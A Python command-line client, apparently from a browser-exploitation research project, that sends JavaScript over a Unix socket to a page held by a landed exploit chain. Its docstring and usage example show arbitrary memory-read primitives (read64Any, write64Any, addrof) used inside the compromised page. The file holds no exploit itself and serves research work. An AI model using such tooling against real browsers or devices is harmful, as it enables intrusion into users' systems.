#!/usr/bin/env python3
"""Send JS to a held Air roll's eval socket (RESEARCH.md §4.4.1 Channel A).

Usage:
  tools/ncctl.py --sock <run>/eval/ctl.sock 'return String(location.href)'
  tools/ncctl.py --sock <run>/eval/ctl.sock --timeout 20 <<'EOF'
  return '0x'+BigInt(window.read64Any(BigInt(window.w18info.base))).toString(16)
  EOF

The socket exists only while the pwn is HOLDING a landed chain and the roll
was started with W18_EVAL=1.  Each connection sends ONE JSON line
{"id":..,"js":"<function body>","timeout":<sec>} and reads one JSON line
back: {"id":..,"ok":1,"ms":..,"v":..} or {"id":..,"ok":0,"ms":..,"err":..}.
The `js` string is a FUNCTION BODY (it may `return`), evaluated in the held
page's global scope -- read64Any, write64Any, addrof, __D, __nc, __pg are all
in scope.  A snippet that wedges the JS thread stops the channel for the rest
of the hold (reported once as err=timeout, never retried).
"""
import argparse
import json
import socket
import sys

a = argparse.ArgumentParser()
a.add_argument("--sock", required=True)
a.add_argument("--timeout", type=float, default=10.0)
a.add_argument("js", nargs="?")
a = a.parse_args()


def one(i, js):
    """One request per connection (the server serves exactly one request per
    connection -- arroll.eval_serve; RESEARCH.md §4.4.1): reconnect for
    every line instead of reusing a socket the server closes."""
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(a.timeout + 5)
    try:
        s.connect(a.sock)
        s.sendall((json.dumps({"id": i, "js": js, "timeout": a.timeout})
                   + "\n").encode())
        buf = b""
        while not buf.endswith(b"\n"):
            c = s.recv(65536)
            if not c:
                break
            buf += c
        sys.stdout.write(buf.decode("utf-8", "replace"))
        sys.stdout.flush()
    finally:
        s.close()


for i, js in enumerate([a.js] if a.js is not None else sys.stdin.read().splitlines()):
    if not js.strip():
        continue
    one(i, js)
